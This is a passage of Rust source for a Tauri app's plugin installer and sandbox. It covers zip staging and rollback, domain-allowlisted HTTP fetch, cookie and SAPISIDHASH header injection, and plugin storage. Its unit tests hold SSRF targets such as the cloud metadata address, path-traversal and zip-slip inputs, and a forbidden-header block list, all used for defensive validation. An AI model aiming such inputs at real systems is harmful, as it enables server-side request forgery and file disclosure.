#[tauri::command]
pub fn plugin_stage_dev_package(
    app: AppHandle,
    state: State<'_, PluginStagingState>,
    file_name: String,
    expected_sha256: Option<String>,
) -> Result<StagedPluginPreview, String> {
    let trimmed = file_name.trim();
    if trimmed.is_empty()
        || !trimmed.ends_with(".plipx")
        || trimmed.contains('/')
        || trimmed.contains('\\')
        || trimmed.contains("..")
    {
        return Err("invalid_plugin_path".to_owned());
    }
    let dir = dev_workspace_plugins_dir().ok_or_else(|| "dev_plugins_dir_missing".to_owned())?;
    let path = dir.join(trimmed);
    let bytes = fs::read(&path).map_err(|_| "download_failed".to_owned())?;
    let app_version = app.package_info().version.to_string();
    stage_bytes(
        &state,
        bytes,
        expected_sha256.as_deref(),
        &app_version,
        current_plugin_platform(),
    )
}

fn reconcile_vault_for_manifest(
    secrets_dir: &Path,
    manifest: &SourceManifest,
) -> Result<(), String> {
    if crate::plugin_secrets::manifest_auth_kind(manifest) == "none" {
        crate::plugin_secrets::clear_plugin_secrets(secrets_dir, &manifest.id)
    } else {
        crate::plugin_secrets::prune_vault_origins(secrets_dir, &manifest.id, &manifest.domains)
    }
}

#[tauri::command]
pub fn plugin_commit_staged(
    app: AppHandle,
    state: State<'_, PluginStagingState>,
    stage_id: String,
) -> Result<SourceManifest, String> {
    let staged = {
        let mut guard = state.staged.lock().map_err(|_| "staging_error".to_owned())?;
        guard
            .entries
            .remove(&stage_id)
            .ok_or_else(|| "staged_plugin_missing".to_owned())?
    };
    let (inspected, _) = inspect_zip_manifest(&staged.bytes)?;
    if inspected.id != staged.manifest.id || inspected.version != staged.manifest.version {
        return Err("staged_plugin_mismatch".into());
    }
    let app_version = app.package_info().version.to_string();
    let platform = current_plugin_platform();
    check_manifest_compatibility(&inspected, &app_version, platform)?;
    crate::plugin_secrets::close_plugin_login_window(&app, &staged.manifest.id);
    let root = plugins_root(&app)?;
    let manifest = install_zip_into_root_checked(
        &root,
        staged.bytes,
        Some((&staged.manifest.id, &staged.manifest.version)),
        Some((&app_version, platform)),
    )?;
    let secrets_dir = crate::plugin_secrets::secrets_root(&app)?;
    let _ = reconcile_vault_for_manifest(&secrets_dir, &manifest);
    Ok(manifest)
}

#[tauri::command]
pub fn plugin_discard_staged(
    state: State<'_, PluginStagingState>,
    stage_id: String,
) -> Result<(), String> {
    let mut guard = state.staged.lock().map_err(|_| "staging_error".to_owned())?;
    guard.entries.remove(&stage_id);
    Ok(())
}

fn rollback_in_root_checked(
    root: &Path,
    secrets_dir: Option<&Path>,
    plugin_id: &str,
    app_version: Option<&str>,
    platform: Option<&str>,
) -> Result<SourceManifest, String> {
    if !is_valid_plugin_id(plugin_id) {
        return Err("invalid_plugin_id".into());
    }
    let _lifecycle_guard = LIFECYCLE_LOCK
        .lock()
        .map_err(|_| "lifecycle_lock_error".to_owned())?;
    let dest = root.join(plugin_id);
    let backup = root.join(format!("{plugin_id}.bak"));
    if !backup.is_dir() {
        return Err("plugin_backup_missing".into());
    }
    let manifest = read_manifest_from_dir(&backup)?;
    if manifest.id != plugin_id {
        return Err("invalid_plugin_id".into());
    }
    read_and_validate_entry_file(&backup.join(&manifest.entry))?;
    if let (Some(ver), Some(plat)) = (app_version, platform) {
        check_manifest_compatibility(&manifest, ver, plat)?;
    }
    let old_tmp = root.join(format!(".staging-rollback-{}", uuid::Uuid::new_v4()));
    let moved_dest = if dest.exists() {
        fs::rename(&dest, &old_tmp).map_err(|e| e.to_string())?;
        true
    } else {
        false
    };
    if let Err(err) = fs::rename(&backup, &dest) {
        if moved_dest {
            let _ = fs::rename(&old_tmp, &dest);
        }
        return Err(err.to_string());
    }
    if moved_dest {
        let _ = fs::remove_dir_all(&old_tmp);
    }
    if let Some(dir) = secrets_dir {
        reconcile_vault_for_manifest(dir, &manifest)?;
    }
    Ok(manifest)
}

#[cfg(test)]
fn rollback_in_root(root: &Path, plugin_id: &str) -> Result<SourceManifest, String> {
    rollback_in_root_checked(root, None, plugin_id, None, None)
}

#[tauri::command]
pub fn plugin_rollback(app: AppHandle, plugin_id: String) -> Result<SourceManifest, String> {
    crate::plugin_secrets::close_plugin_login_window(&app, &plugin_id);
    let root = plugins_root(&app)?;
    let secrets_dir = crate::plugin_secrets::secrets_root(&app)?;
    let app_version = app.package_info().version.to_string();
    rollback_in_root_checked(
        &root,
        Some(&secrets_dir),
        &plugin_id,
        Some(&app_version),
        Some(current_plugin_platform()),
    )
}

/// Remove orphaned staging directories and temporary secret files left behind by
/// an interrupted install, rollback, vault write, or browser cookie import.
fn prune_orphan_plugin_temp_files_in(plugins_dir: &Path, secrets_dir: &Path) -> Result<(), String> {
    if plugins_dir.is_dir() {
        for entry in fs::read_dir(plugins_dir).map_err(|e| e.to_string())? {
            let entry = entry.map_err(|e| e.to_string())?;
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.starts_with(".staging-") {
                let path = entry.path();
                if path.is_dir() {
                    let _ = fs::remove_dir_all(&path);
                } else {
                    let _ = fs::remove_file(&path);
                }
            }
        }
    }
    if secrets_dir.is_dir() {
        for entry in fs::read_dir(secrets_dir).map_err(|e| e.to_string())? {
            let entry = entry.map_err(|e| e.to_string())?;
            let name = entry.file_name().to_string_lossy().into_owned();
            let is_temp =
                name.starts_with(".tmp-") || (name.starts_with(".browser-") && name.ends_with(".tmp"));
            if is_temp {
                let path = entry.path();
                if path.is_dir() {
                    let _ = fs::remove_dir_all(&path);
                } else {
                    let _ = fs::remove_file(&path);
                }
            }
        }
    }
    Ok(())
}

pub fn prune_orphan_plugin_temp_files(app: &AppHandle) -> Result<(), String> {
    let plugins_dir = plugins_root(app)?;
    let secrets_dir = crate::plugin_secrets::secrets_root(app)?;
    prune_orphan_plugin_temp_files_in(&plugins_dir, &secrets_dir)
}

#[derive(Clone, Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginHttpAuthSpec {
    pub kind: String,
    pub origin: String,
}

#[derive(Clone, Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginHttpRequest {
    pub url: String,
    #[serde(default)]
    pub method: Option<String>,
    #[serde(default)]
    pub headers: HashMap<String, String>,
    #[serde(default)]
    pub body: Option<String>,
    #[serde(default)]
    pub timeout_ms: Option<u64>,
    #[serde(default)]
    pub auth: Option<PluginHttpAuthSpec>,
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginHttpResponse {
    pub status: u16,
    pub url: String,
    pub headers: HashMap<String, String>,
    pub body_text: String,
}

fn is_forbidden_plugin_header(name: &str) -> bool {
    matches!(
        name.to_ascii_lowercase().as_str(),
        "host"
            | "cookie"
            | "cookie2"
            | "authorization"
            | "proxy-authorization"
            | "content-length"
            | "origin"
            | "referer"
            | "transfer-encoding"
            | "connection"
            | "keep-alive"
            | "upgrade"
            | "te"
            | "trailer"
    )
}

pub fn plugin_kv_key(plugin_id: &str, key: &str) -> Result<String, String> {
    if !is_valid_plugin_id(plugin_id) {
        return Err("invalid_plugin_id".into());
    }
    let trimmed = key.trim();
    if trimmed.is_empty()
        || trimmed.len() > 128
        || !trimmed
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b':'))
    {
        return Err("invalid_plugin_storage_key".into());
    }
    Ok(format!("plugin:{plugin_id}:{trimmed}"))
}

pub(crate) fn read_installed_manifest(app: &AppHandle, plugin_id: &str) -> Result<SourceManifest, String> {
    if !is_valid_plugin_id(plugin_id) {
        return Err("invalid_plugin_id".into());
    }
    let root = plugins_root(app)?;
    read_manifest_from_dir(&root.join(plugin_id))
}

#[tauri::command]
pub fn plugin_read_entry(app: AppHandle, plugin_id: String) -> Result<String, String> {
    let manifest = read_installed_manifest(&app, &plugin_id)?;
    let root = plugins_root(&app)?;
    let entry_path = resolve_plugin_file(&root, &plugin_id, &manifest.entry)?;
    read_and_validate_entry_file(&entry_path)
}

#[tauri::command]
pub async fn plugin_http_fetch(
    app: AppHandle,
    plugin_id: String,
    request: PluginHttpRequest,
) -> Result<PluginHttpResponse, String> {
    let manifest = read_installed_manifest(&app, &plugin_id)?;
    if !is_https_url_allowed(&request.url, &manifest.domains) {
        return Err("domain_not_allowed".into());
    }
    let method = match request.method.as_deref().unwrap_or("GET").to_ascii_uppercase().as_str() {
        "GET" => Method::GET,
        "POST" => Method::POST,
        "HEAD" => Method::HEAD,
        _ => return Err("method_not_allowed".into()),
    };
    let normalized_auth_origin = if let Some(auth) = &request.auth {
        if auth.kind != "sapisidhash" || !should_inject_cookie(&request.url, &auth.origin) {
            return Err("invalid_auth_origin".into());
        }
        let parsed_origin =
            Url::parse(&auth.origin).map_err(|_| "invalid_auth_origin".to_owned())?;
        if parsed_origin.scheme() != "https" {
            return Err("invalid_auth_origin".into());
        }
        Some(parsed_origin.origin().ascii_serialization())
    } else {
        None
    };
    let timeout_secs = request
        .timeout_ms
        .unwrap_or(15_000)
        .div_ceil(1000)
        .clamp(1, 30);
    let client = crate::http_client::https_only_no_redirect(8, timeout_secs)
        .map_err(|_| "network".to_owned())?;
    let secrets_dir = crate::plugin_secrets::secrets_root(&app)?;
    let mut headers = HeaderMap::new();
    for (k, v) in &request.headers {
        if is_forbidden_plugin_header(k) {
            continue;
        }
        if let (Ok(name), Ok(value)) = (HeaderName::from_bytes(k.as_bytes()), HeaderValue::from_str(v)) {
            headers.insert(name, value);
        }
    }
    if let Some(cookie_header) =
        crate::plugin_secrets::cookie_header_for_request(&secrets_dir, &plugin_id, &request.url)
    {
        if let Ok(value) = HeaderValue::from_str(&cookie_header) {
            headers.insert(reqwest::header::COOKIE, value);
        }
    }
    for (k, v) in
        crate::plugin_secrets::headers_for_request(&secrets_dir, &plugin_id, &request.url)
    {
        if let (Ok(name), Ok(value)) = (HeaderName::from_bytes(k.as_bytes()), HeaderValue::from_str(&v)) {
            headers.insert(name, value);
        }
    }
    if let Some(ref origin) = normalized_auth_origin {
        let Some(sapisid) =
            crate::plugin_secrets::sapisid_for_origin(&secrets_dir, &plugin_id, origin)
        else {
            return Err("auth_required".into());
        };
        let ts = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map_err(|_| "network".to_owned())?
            .as_secs();
        let sig = compute_sapisidhash(&sapisid, origin, ts);
        if let Ok(value) = HeaderValue::from_str(&sig) {
            headers.insert(reqwest::header::AUTHORIZATION, value);
        }
        if let Ok(origin_value) = HeaderValue::from_str(origin) {
            headers.insert(reqwest::header::ORIGIN, origin_value);
        }
    }
    let mut builder = client.request(method, &request.url).headers(headers);
    if let Some(body) = request.body {
        if body.len() > MAX_PLUGIN_HTTP_BODY_BYTES {
            return Err("request_too_large".into());
        }
        builder = builder.body(body);
    }
    let mut response = builder.send().await.map_err(|err| {
        if err.is_timeout() {
            "timeout".to_owned()
        } else {
            "network".to_owned()
        }
    })?;
    let status = response.status().as_u16();
    let final_url = response.url().to_string();
    let mut set_cookies = Vec::new();
    let mut resp_headers = HashMap::new();
    for (name, value) in response.headers() {
        if name.as_str().eq_ignore_ascii_case("set-cookie") {
            if let Ok(raw_cookie) = value.to_str() {
                set_cookies.push(raw_cookie.to_owned());
            }
            continue;
        }
        if let Ok(text) = value.to_str() {
            resp_headers.insert(name.as_str().to_ascii_lowercase(), text.to_owned());
        }
    }
    if !set_cookies.is_empty()
        && crate::plugin_secrets::should_persist_response_set_cookies(
            &secrets_dir,
            &plugin_id,
            &manifest,
        )
    {
        let _ = crate::plugin_secrets::merge_origin_set_cookies(
            &secrets_dir,
            &plugin_id,
            &final_url,
            &set_cookies,
        );
    }
    let mut buf = Vec::new();
    while let Some(chunk) = response.chunk().await.map_err(|_| "network".to_owned())? {
        if buf.len().saturating_add(chunk.len()) > MAX_PLUGIN_HTTP_BODY_BYTES {
            return Err("response_too_large".into());
        }
        buf.extend_from_slice(&chunk);
    }
    let body_text = String::from_utf8(buf).map_err(|_| "invalid_response".to_owned())?;
    Ok(PluginHttpResponse {
        status,
        url: final_url,
        headers: resp_headers,
        body_text,
    })
}

fn is_allowed_asset_mime(mime: &str) -> bool {
    matches!(
        mime,
        "image/jpeg" | "image/png" | "image/webp" | "image/gif"
    )
}

fn is_safe_download_redirect(target: &Url, manifest: &SourceManifest) -> bool {
    // Book download mirrors often redirect to dedicated CDN/file hosts; still allow only
    // non-private HTTPS targets and NEVER send cookies to a redirected origin unless allowed & exact match.
    let _ = manifest;
    is_safe_public_https_url(target)
}

/// Fetch a bounded cover/thumbnail image declared under `manifest.asset_domains`.
/// Never injects cookies or follows redirects.
#[tauri::command]
pub async fn plugin_fetch_asset(
    app: AppHandle,
    plugin_id: String,
    url: String,
) -> Result<String, String> {
    let manifest = read_installed_manifest(&app, &plugin_id)?;
    if manifest.asset_domains.is_empty() || !is_https_url_allowed(&url, &manifest.asset_domains) {
        return Err("asset_domain_not_allowed".into());
    }
    let client = crate::http_client::https_only_no_redirect(5, 8)
        .map_err(|_| "network".to_owned())?;
    let mut response = client
        .get(&url)
        .send()
        .await
        .map_err(|_| "cover_unavailable".to_owned())?;
    let mime = response
        .headers()
        .get("content-type")
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.split(';').next())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    if !response.status().is_success()
        || response
            .content_length()
            .is_some_and(|n| n > MAX_PLUGIN_ASSET_BYTES as u64)
        || !is_allowed_asset_mime(&mime)
    {
        return Err("cover_unavailable".into());
    }
    let mut bytes = Vec::new();
    while let Some(chunk) = response
        .chunk()
        .await
        .map_err(|_| "cover_unavailable".to_owned())?
    {
        if bytes.len().saturating_add(chunk.len()) > MAX_PLUGIN_ASSET_BYTES {
            return Err("cover_unavailable".into());
        }
        bytes.extend_from_slice(&chunk);
    }
    if bytes.is_empty() {
        return Err("cover_unavailable".into());
    }
    Ok(format!("data:{mime};base64,{}", STANDARD.encode(bytes)))
}

/// Download a bounded binary book/file returned by a plugin without buffering it inside
/// the sandbox JS runtime. Initial URL must match `manifest.domains`; cookies stay bound
/// strictly to exact matching origins across redirects.
#[tauri::command]
pub async fn plugin_download_file(
    app: AppHandle,
    plugin_id: String,
    url: String,
    headers: Option<HashMap<String, String>>,
) -> Result<ipc::Response, String> {
    let manifest = read_installed_manifest(&app, &plugin_id)?;
    if !is_https_url_allowed(&url, &manifest.domains) {
        return Err("domain_not_allowed".into());
    }
    let secrets_dir = crate::plugin_secrets::secrets_root(&app)?;
    let client = crate::http_client::https_only_no_redirect(10, 270)
        .map_err(|_| "network".to_owned())?;

    let mut current = Url::parse(&url).map_err(|_| "invalid_response".to_owned())?;
    let initial_origin = current.origin();
    let initial_referer = format!("{}/", initial_origin.ascii_serialization());
    let custom_headers = headers.unwrap_or_default();

    for hop in 0..=MAX_PLUGIN_DOWNLOAD_REDIRECTS {
        let mut req_headers = HeaderMap::new();
        if current.origin() == initial_origin {
            for (k, v) in &custom_headers {
                if is_forbidden_plugin_header(k) {
                    continue;
                }
                if let (Ok(name), Ok(val)) =
                    (HeaderName::from_bytes(k.as_bytes()), HeaderValue::from_str(v))
                {
                    req_headers.insert(name, val);
                }
            }
            if let Ok(val) = HeaderValue::from_str(&initial_referer) {
                req_headers.insert(reqwest::header::REFERER, val);
            }
        }
        if is_https_url_allowed(current.as_str(), &manifest.domains) {
            if let Some(cookie_header) = crate::plugin_secrets::cookie_header_for_request(
                &secrets_dir,
                &plugin_id,
                current.as_str(),
            ) {
                if let Ok(val) = HeaderValue::from_str(&cookie_header) {
                    req_headers.insert(reqwest::header::COOKIE, val);
                }
            }
            for (k, v) in crate::plugin_secrets::headers_for_request(
                &secrets_dir,
                &plugin_id,
                current.as_str(),
            ) {
                if let (Ok(name), Ok(val)) =
                    (HeaderName::from_bytes(k.as_bytes()), HeaderValue::from_str(&v))
                {
                    req_headers.insert(name, val);
                }
            }
        }
        let mut response = client
            .get(current.clone())
            .headers(req_headers)
            .send()
            .await
            .map_err(|err| {
                if err.is_timeout() {
                    "timeout".to_owned()
                } else {
                    "network".to_owned()
                }
            })?;

        if response.status().is_redirection() {
            if hop == MAX_PLUGIN_DOWNLOAD_REDIRECTS {
                return Err("file_unavailable".into());
            }
            let Some(loc) = response
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
            else {
                return Err("file_unavailable".into());
            };
            let next = current
                .join(loc)
                .map_err(|_| "file_unavailable".to_owned())?;
            if !is_safe_download_redirect(&next, &manifest) {
                return Err("domain_not_allowed".into());
            }
            current = next;
            continue;
        }

        if response.status().as_u16() == 401 || response.status().as_u16() == 403 {
            return Err("auth_required".into());
        }
        if response.status().as_u16() == 429 {
            return Err("rate_limited".into());
        }
        if !response.status().is_success() {
            return Err("file_unavailable".into());
        }
        let mime = response
            .headers()
            .get(reqwest::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_ascii_lowercase();
        if mime.contains("text/html") || mime.contains("application/json") {
            return Err("file_unavailable".into());
        }
        if response
            .content_length()
            .is_some_and(|n| n > MAX_PLUGIN_DOWNLOAD_BYTES as u64)
        {
            return Err("too_large".into());
        }

        let mut bytes = Vec::new();
        while let Some(chunk) = response
            .chunk()
            .await
            .map_err(|_| "network".to_owned())?
        {
            if bytes.len().saturating_add(chunk.len()) > MAX_PLUGIN_DOWNLOAD_BYTES {
                return Err("too_large".into());
            }
            bytes.extend_from_slice(&chunk);
        }
        if bytes.is_empty() {
            return Err("file_unavailable".into());
        }
        return Ok(ipc::Response::new(bytes));
    }
    Err("file_unavailable".into())
}

#[tauri::command]
pub async fn plugin_storage_get(
    app: AppHandle,
    plugin_id: String,
    key: String,
) -> Result<Option<String>, String> {
    let scoped = plugin_kv_key(&plugin_id, &key)?;
    crate::db::read_database(&app, move |conn| {
        let mut statement = conn.prepare_cached("SELECT value FROM kv WHERE key = ?1")?;
        statement.query_row(params![scoped], |row| row.get(0)).optional()
    })
    .await
}

#[tauri::command]
pub async fn plugin_storage_set(
    app: AppHandle,
    plugin_id: String,
    key: String,
    value: String,
) -> Result<(), String> {
    if value.len() > MAX_PLUGIN_KV_VALUE_BYTES {
        return Err("plugin_storage_value_too_large".into());
    }
    let _ = read_installed_manifest(&app, &plugin_id)?;
    let scoped = plugin_kv_key(&plugin_id, &key)?;
    let start = format!("plugin:{plugin_id}:");
    let end = format!("plugin:{plugin_id};");
    crate::db::with_db(&app, move |conn| {
        let exists = conn
            .query_row(
                "SELECT 1 FROM kv WHERE key = ?1",
                params![scoped],
                |_| Ok(true),
            )
            .optional()
            .map_err(|e| e.to_string())?
            .unwrap_or(false);
        if !exists {
            let count: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM kv WHERE key >= ?1 AND key < ?2",
                    params![start, end],
                    |row| row.get(0),
                )
                .map_err(|e| e.to_string())?;
            if count >= MAX_PLUGIN_KV_KEYS {
                return Err("plugin_storage_quota_exceeded".into());
            }
        }
        conn.execute(
            "INSERT OR REPLACE INTO kv (key, value) VALUES (?1, ?2)",
            params![scoped, value],
        )
        .map(|_| ())
        .map_err(|e| e.to_string())
    })
    .await
}

#[tauri::command]
pub async fn plugin_storage_remove(
    app: AppHandle,
    plugin_id: String,
    key: String,
) -> Result<(), String> {
    let scoped = plugin_kv_key(&plugin_id, &key)?;
    crate::db::with_db(&app, move |conn| {
        conn.execute("DELETE FROM kv WHERE key = ?1", params![scoped])
            .map(|_| ())
            .map_err(|e| e.to_string())
    })
    .await
}

#[tauri::command]
pub async fn plugin_uninstall(
    app: AppHandle,
    plugin_id: String,
    clear_auth: Option<bool>,
) -> Result<(), String> {
    if !is_valid_plugin_id(&plugin_id) {
        return Err("invalid_plugin_id".into());
    }
    crate::plugin_secrets::close_plugin_login_window(&app, &plugin_id);
    let should_clear_auth = clear_auth.unwrap_or(false);
    {
        let _lifecycle_guard = LIFECYCLE_LOCK
            .lock()
            .map_err(|_| "lifecycle_lock_error".to_owned())?;
        let root = plugins_root(&app)?;
        let dest = root.join(&plugin_id);
        let backup = root.join(format!("{plugin_id}.bak"));
        if dest.exists() {
            fs::remove_dir_all(&dest).map_err(|e| e.to_string())?;
        }
        if backup.exists() {
            fs::remove_dir_all(&backup).map_err(|e| e.to_string())?;
        }
        if should_clear_auth {
            let secrets_dir = crate::plugin_secrets::secrets_root(&app)?;
            crate::plugin_secrets::clear_plugin_secrets(&secrets_dir, &plugin_id)?;
        }
    }
    let start = format!("plugin:{plugin_id}:");
    let end = format!("plugin:{plugin_id};");
    let session_key = format!("plugin:{plugin_id}:__session");
    crate::db::with_db(&app, move |conn| {
        if should_clear_auth {
            conn.execute(
                "DELETE FROM kv WHERE key >= ?1 AND key < ?2",
                params![start, end],
            )
            .map(|_| ())
            .map_err(|e| e.to_string())
        } else {
            conn.execute(
                "DELETE FROM kv WHERE key >= ?1 AND key < ?2 AND key != ?3",
                params![start, end, session_key],
            )
            .map(|_| ())
            .map_err(|e| e.to_string())
        }
    })
    .await
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Shared with `src/core/plugins/sourceProtocol.test.mjs` so the TS packer/registry
    /// validator and this install-time validator can never drift apart.
    #[test]
    fn manifest_validation_matches_shared_fixture_cases() {
        let fixture: Value = serde_json::from_str(include_str!(
            "../../src/core/plugins/fixtures/manifest-cases.json"
        ))
        .expect("fixture json");
        let base = fixture["base"].as_object().expect("base object").clone();
        let mut mismatches = Vec::new();
        for case in fixture["cases"].as_array().expect("cases array") {
            let name = case["name"].as_str().unwrap_or("?");
            let expected = case["valid"].as_bool().expect("valid flag");
            let mut manifest = base.clone();
            for (key, value) in case["patch"].as_object().expect("patch object") {
                if value.is_null() {
                    manifest.remove(key);
                } else {
                    manifest.insert(key.clone(), value.clone());
                }
            }
            let actual = serde_json::from_value::<SourceManifest>(Value::Object(manifest))
                .map_err(|e| e.to_string())
                .and_then(validate_manifest)
                .is_ok();
            if actual != expected {
                mismatches.push(format!("{name}: expected valid={expected}, got valid={actual}"));
            }
        }
        assert!(mismatches.is_empty(), "{mismatches:#?}");
    }

    #[test]
    fn validates_https_domain_allowlist_and_blocks_ssrf() {
        let domains = vec!["z-library.sk".to_owned(), "*.cdn-zlib.sk".to_owned()];
        assert!(is_https_url_allowed("https://z-library.sk/eapi/book/search", &domains));
        assert!(is_https_url_allowed("https://covers.cdn-zlib.sk/1.jpg", &domains));
        assert!(!is_https_url_allowed("https://evilcdn-zlib.sk/1.jpg", &domains));
        assert!(!is_https_url_allowed("http://z-library.sk/eapi/book/search", &domains));
        assert!(!is_https_url_allowed("https://user:pass@z-library.sk/", &domains));
        let all = vec!["127.0.0.1".to_owned(), "localhost".to_owned(), "169.254.169.254".to_owned()];
        assert!(!is_https_url_allowed("https://127.0.0.1/latest", &all));
        assert!(!is_https_url_allowed("https://localhost/admin", &all));
        assert!(!is_https_url_allowed("https://169.254.169.254/meta", &all));

        for blocked in [
            "http://example.com/plugin.plipx",
            "https://user:pass@example.com/plugin.plipx",
            "https://localhost./plugin.plipx",
            "https://127.0.0.1/plugin.plipx",
            "https://[::1]/plugin.plipx",
        ] {
            assert!(!is_safe_public_https_url(&Url::parse(blocked).unwrap()), "expected blocked: {blocked}");
        }
        assert!(is_safe_public_https_url(&Url::parse("https://example.com/plugins/registry.json").unwrap()));
    }

    #[test]
    fn injects_cookies_only_for_exact_origin() {
        assert!(should_inject_cookie("https://z-library.sk/a", "https://z-library.sk"));
        assert!(!should_inject_cookie("https://covers.z-library.sk/a", "https://z-library.sk"));
        assert!(!should_inject_cookie("https://z-library.sk:8443/a", "https://z-library.sk"));
        assert!(!should_inject_cookie("http://z-library.sk/a", "https://z-library.sk"));
    }

    #[test]
    fn computes_deterministic_sapisidhash() {
        let header = compute_sapisidhash("secret_id", "https://www.youtube.com", 1_700_000_000);
        assert!(header.starts_with("SAPISIDHASH 1700000000_"));
        assert_eq!(header.len(), "SAPISIDHASH 1700000000_".len() + 40);
        assert_eq!(header, compute_sapisidhash("secret_id", "https://www.youtube.com", 1_700_000_000));
    }

    #[test]
    fn rejects_path_traversal_in_plugin_files() {
        let root = Path::new("/tmp/plip-plugins");
        assert!(resolve_plugin_file(root, "plip.zlib", "index.js").is_ok());
        assert!(resolve_plugin_file(root, "../evil", "index.js").is_err());
        assert!(resolve_plugin_file(root, "plip.zlib", "../other/index.js").is_err());
        assert!(resolve_plugin_file(root, "plip.zlib", "/etc/passwd").is_err());
    }

    #[test]
    fn isolates_plugin_storage_keys_and_blocks_spoofed_headers() {
        assert_eq!(
            plugin_kv_key("plip.zlib", "preferred_site").unwrap(),
            "plugin:plip.zlib:preferred_site"
        );
        assert!(plugin_kv_key("../bad", "k").is_err());
        assert!(plugin_kv_key("plip.zlib", "bad key/with slash").is_err());
        for forbidden in ["Cookie", "Cookie2", "Authorization", "Host", "Transfer-Encoding", "Connection", "TE"] {
            assert!(is_forbidden_plugin_header(forbidden), "should forbid: {forbidden}");
        }
        assert!(!is_forbidden_plugin_header("Accept-Language"));
    }

    fn build_zip(files: &[(&str, &str)]) -> Vec<u8> {
        use std::io::Write;
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut writer = zip::ZipWriter::new(&mut cursor);
            let options = zip::write::SimpleFileOptions::default();
            for (name, body) in files {
                writer.start_file(*name, options).unwrap();
                writer.write_all(body.as_bytes()).unwrap();
            }
            writer.finish().unwrap();
        }
        cursor.into_inner()
    }

    #[test]
    fn installs_updates_rolls_back_and_rejects_zip_slip() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("plugins");

        let bad_zip = build_zip(&[("../escape.js", "evil()")]);
        assert_eq!(
            install_zip_into_root(&root, bad_zip).unwrap_err(),
            "invalid_plugin_path"
        );

        let v1_manifest = serde_json::json!({
            "id": "plip.zlib",
            "name": "Zlib Source",
            "version": "1.0.0",
            "minAppVersion": "1.0.0",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["z-library.sk"],
            "entry": "index.js"
        })
        .to_string();
        let v1_zip = build_zip(&[("manifest.json", &v1_manifest), ("index.js", "module.exports = { v: 1 };")]);
        assert_eq!(install_zip_into_root(&root, v1_zip).unwrap().version, "1.0.0");
        assert!(!list_plugins_in_root(&root).unwrap()[0].has_backup);

        let v2_manifest = v1_manifest.replace("1.0.0", "1.1.0");
        let v2_zip = build_zip(&[("manifest.json", &v2_manifest), ("index.js", "module.exports = { v: 2 };")]);
        assert_eq!(install_zip_into_root(&root, v2_zip).unwrap().version, "1.1.0");
        let listed = list_plugins_in_root(&root).unwrap();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].manifest.version, "1.1.0");
        assert!(listed[0].has_backup);

        let rolled = rollback_in_root(&root, "plip.zlib").unwrap();
        assert_eq!(rolled.version, "1.0.0");
        assert!(!list_plugins_in_root(&root).unwrap()[0].has_backup);
        assert!(fs::read_to_string(root.join("plip.zlib/index.js")).unwrap().contains("v: 1"));
    }

    #[test]
    fn validates_asset_mimes_and_blocks_private_download_redirects() {
        assert!(is_allowed_asset_mime("image/jpeg"));
        assert!(is_allowed_asset_mime("image/webp"));
        assert!(!is_allowed_asset_mime("text/html"));
        assert!(!is_allowed_asset_mime("image/svg+xml"));

        let manifest = validate_manifest(SourceManifest {
            id: "plip.zlib".into(),
            name: "Zlib".into(),
            version: "1.0.0".into(),
            min_app_version: "1.0.0".into(),
            platforms: vec!["desktop".into()],
            capabilities: vec!["book-download".into()],
            domains: vec!["z-library.sk".into()],
            asset_domains: vec!["*.cdn-zlib.sk".into()],
            url_match_patterns: vec![],
            auth: None,
            entry: "index.js".into(),
            locales: HashMap::new(),
        })
        .unwrap();

        assert!(is_safe_download_redirect(
            &Url::parse("https://dln1.example-cdn.net/book.epub").unwrap(),
            &manifest
        ));
        assert!(!is_safe_download_redirect(
            &Url::parse("http://dln1.example-cdn.net/book.epub").unwrap(),
            &manifest
        ));
        assert!(!is_safe_download_redirect(
            &Url::parse("https://127.0.0.1/secret").unwrap(),
            &manifest
        ));
        assert!(!is_safe_download_redirect(
            &Url::parse("https://169.254.169.254/latest/meta-data").unwrap(),
            &manifest
        ));
    }

    #[test]
    fn stages_validates_sha256_and_commits_staged_archive() {
        let state = PluginStagingState::default();
        let manifest_json = serde_json::json!({
            "id": "plip.zlib",
            "name": "Zlib Source",
            "version": "1.0.0",
            "minAppVersion": "1.0.2",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["z-library.sk"],
            "entry": "index.js"
        })
        .to_string();
        let archive = build_zip(&[("manifest.json", &manifest_json), ("index.js", "module.exports = {};")]);
        let expected = sha256_hex(&archive);

        assert_eq!(
            stage_bytes(&state, archive.clone(), Some("0000deadbeef"), "1.0.2", "desktop").unwrap_err(),
            "sha256_mismatch"
        );
        let preview = stage_bytes(&state, archive, Some(&expected), "1.0.2", "desktop").unwrap();
        assert_eq!(preview.manifest.id, "plip.zlib");
        assert_eq!(preview.sha256, expected);

        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("plugins");
        let staged_bytes = state
            .staged
            .lock()
            .unwrap()
            .entries
            .remove(&preview.stage_id)
            .unwrap()
            .bytes;
        let installed = install_zip_into_root(&root, staged_bytes).unwrap();
        assert_eq!(installed.id, "plip.zlib");
    }

    #[test]
    fn rejects_zip_toctou_duplicates_symlinks_and_oversize_entry() {
        let manifest_json = serde_json::json!({
            "id": "plip.test",
            "name": "Test",
            "version": "1.0.0",
            "minAppVersion": "1.0.2",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["example.com"],
            "entry": "index.js"
        })
        .to_string();

        // Case-insensitive duplicate path (manifest.json + MANIFEST.JSON) must be rejected.
        let dup_zip = build_zip(&[
            ("manifest.json", &manifest_json),
            ("MANIFEST.JSON", &manifest_json),
            ("index.js", "module.exports = {};"),
        ]);
